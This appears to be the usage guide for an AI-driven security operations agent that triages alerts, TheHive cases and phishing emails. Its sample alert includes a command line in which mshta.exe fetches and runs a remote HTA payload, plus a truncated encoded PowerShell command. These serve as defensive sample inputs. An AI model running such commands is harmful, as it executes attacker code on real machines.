# 📖 Usage Guide

This guide explains how to use the Vinci Logic SOC Agent for security investigations.

---

## Starting the Agent

```bash
# Navigate to the project directory
cd vinci-logic-soc-agent

# Activate virtual environment (if used)
source venv/bin/activate

# Start the agent
python src/soc_agent.py
```

You'll see the main menu:

```
=== SOC Agent with TheHive Integration ===

Choose mode:
1. Analyze an alert
2. Analyze a TheHive case
3. Analyze an email
Your choice (1, 2 or 3):
```

---

## Mode 1: Analyze a Security Alert

This mode analyzes security alerts from sources like:
- Microsoft Defender ATP
- EDR solutions
- SIEM alerts
- Custom alert formats

### How It Works

1. The agent classifies the alert type (malware, impossible travel, brute force, etc.)
2. Collects threat intelligence from multiple sources
3. Queries SIEM for related events
4. Generates a comprehensive investigation report

### Usage

```
Your choice (1, 2 or 3): 1

🔒 Enable data anonymization? (y/n) [default: y]: y
✅ Anonymization enabled with Groq

Analyzing alert...
Alert type detected: malware
```

### Supported Alert Types

| Alert Type | Description | Automated Actions |
|------------|-------------|-------------------|
| `malware` | Malware/trojan detection | IOC lookup, LOLBIN check, SIEM correlation |
| `impossible_travel` | Geographic anomaly | O365 investigation, login analysis |
| `o365_compromise` | Cloud account compromise | Session analysis, action audit |
| `o365_brute_force` | Failed login attempts | Attack pattern analysis |
| `discovery` | Reconnaissance activity | Process/command analysis |
| `lateral_movement` | Network spreading | Host-to-host correlation |

### Sample Alert Format

```
Alert title: 'BatTamper' malware was detected
@timestamp: 2025-01-15T10:45:00Z
host.name: LAPTOP-FIN-078
user.name: john.smith
file.hash.sha256: 748b1f2468f8af45cc3bd1ec0b6dc967a27f2efe1e58882f58821a5279cbf78c
microsoft.defender_atp.threatFamilyName: BatTamper
command line: mshta.exe https://192.95.43.128/payload.hta
```

---

## Mode 2: Analyze a TheHive Case

This mode integrates with TheHive to analyze existing cases.

### Prerequisites

- TheHive instance running and accessible
- Valid API key configured in `.env`

### Usage

```
Your choice (1, 2 or 3): 2

Enter TheHive case ID (e.g., ~53320): ~53320

Analyzing case ~53320...
```

### What the Agent Does

1. Retrieves case details from TheHive
2. Extracts observables (IOCs) from the case
3. Enriches each observable with threat intelligence
4. Searches for similar historical cases
5. Updates the case with findings (optional)

### Output

The agent can:
- Add enrichment results as case comments
- Update case severity based on findings
- Add tags for identified threats
- Link related cases

---

## Mode 3: Analyze an Email

This mode performs comprehensive email phishing analysis.

### Usage

```
Your choice (1, 2 or 3): 3

Enter path to email file (.eml): /path/to/suspicious_email.eml

Analyzing email /path/to/suspicious_email.eml...
📧 Extracting IOCs...
🔍 Enriching via VirusTotal, AbuseIPDB, Shodan...
🤖 Generating SOC report...
```

### Analysis Components

#### 1. Header Analysis
- SPF/DKIM/DMARC authentication check
- Sender reputation analysis
- Routing path inspection
- Spoofing detection

#### 2. Content Analysis
- Phishing indicator detection (25+ patterns)
- Social engineering techniques identification
- Urgency/threat language detection
- Credential harvesting attempts

#### 3. URL Analysis
- Domain extraction and categorization
- URL shortener resolution
- Threat intelligence enrichment
- Redirect chain analysis

#### 4. Image Analysis
- QR code detection and decoding
- Tracking pixel identification
- OCR text extraction
- Brand logo spoofing detection

#### 5. Attachment Analysis
- File hash calculation (MD5, SHA1, SHA256)
- VirusTotal lookup
- Sandbox detonation (if configured)
- Dangerous extension detection

### Phishing Score

The agent calculates a phishing score (0-100):

| Score | Verdict | Action |
|-------|---------|--------|
| 0-25 | CLEAN | Safe to deliver |
| 26-50 | SUSPICIOUS | Manual review recommended |
| 51-75 | LIKELY MALICIOUS | Quarantine recommended |
| 76-100 | MALICIOUS | Block and investigate |

---

## Data Anonymization

The agent includes intelligent anonymization to protect sensitive data.

### How It Works

When enabled, the anonymizer:

**Preserves (for threat intelligence)**:
- External IP addresses
- Malicious domains
- File hashes
- URLs
- Malware names
- CVE numbers

**Anonymizes (for privacy)**:
- Internal usernames → `USER_001`
- Internal hostnames → `HOST_001`
- Internal IP addresses → `IP_INTERNAL_001`
- File paths → `PATH_001`

### Enable/Disable

```
🔒 Enable data anonymization? (y/n) [default: y]: y
```

Or set in `.env`:
```env
ENABLE_ANONYMIZATION=true
```

---

## Understanding the Reports

### Report Structure

All reports follow this standard structure:

```
═══════════════════════════════════════════════════════════════
                    SOC INVESTIGATION REPORT
═══════════════════════════════════════════════════════════════

1. EXECUTIVE SUMMARY
   - Verdict and confidence level
   - Severity assessment
   - Quick overview for management

2. THREAT INTELLIGENCE FINDINGS
   - IOC enrichment results
   - Source correlations
   - Risk indicators

3. ATTACK TIMELINE RECONSTRUCTION
   - Chronological event sequence
   - Kill chain mapping

4. DETAILED TECHNICAL ANALYSIS
   - SIEM query results
   - Forensic artifacts
   - Behavioral analysis

5. MITRE ATT&CK MAPPING
   - Tactics identified
   - Techniques with evidence
   - Sub-techniques where applicable

6. RECOMMENDED ACTIONS
   - Immediate (0-4 hours)
   - Short-term (24-48 hours)
   - Long-term (1 week+)

═══════════════════════════════════════════════════════════════
```

### Verdict Types

| Verdict | Meaning |
|---------|---------|
| `TRUE POSITIVE - MALICIOUS` | Confirmed threat, immediate action required |
| `TRUE POSITIVE - SUSPICIOUS` | Likely threat, investigation recommended |
| `FALSE POSITIVE` | Benign activity, no action needed |
| `INCONCLUSIVE` | Insufficient data, manual review needed |

---

## Advanced Usage

### Command Line Arguments (Future)

```bash
# Analyze alert from file
python src/soc_agent.py --mode alert --file alert.json

# Analyze email
python src/soc_agent.py --mode email --file suspicious.eml

# Analyze TheHive case
python src/soc_agent.py --mode case --id ~53320
```

### Programmatic Usage

```python
from soc_agent import create_agent, investigate_alert

# Create the agent
agent = create_agent()

# Define your alert
alert_text = """
Alert title: Suspicious PowerShell execution
host.name: WORKSTATION-01
user.name: admin
command_line: powershell -enc JABjAGwAaQBlAG4AdAA=...
"""

# Investigate
result = investigate_alert(alert_text, agent, alert_type='malware')
print(result)
```

---

## Best Practices

### 1. Regular Updates

Keep threat intelligence fresh:
```bash
git pull origin main
pip install -r requirements.txt --upgrade
```

### 2. API Rate Limits

Be mindful of API rate limits:
- VirusTotal Free: 4 requests/minute
- AbuseIPDB Free: 1000 requests/day
- Shodan Free: 1 request/second

### 3. Secure Your Keys

- Never commit `.env` to version control
- Rotate API keys periodically
- Use environment-specific configurations

### 4. Review Anonymization

When sharing reports:
- Verify sensitive data is anonymized
- Check for accidental data leakage
- Maintain mapping for internal reference

---

## Next Steps

- [Architecture Guide](ARCHITECTURE.md) - Technical deep dive
- [API Reference](API_REFERENCE.md) - Tool documentation
- [Contributing](../CONTRIBUTING.md) - How to contribute
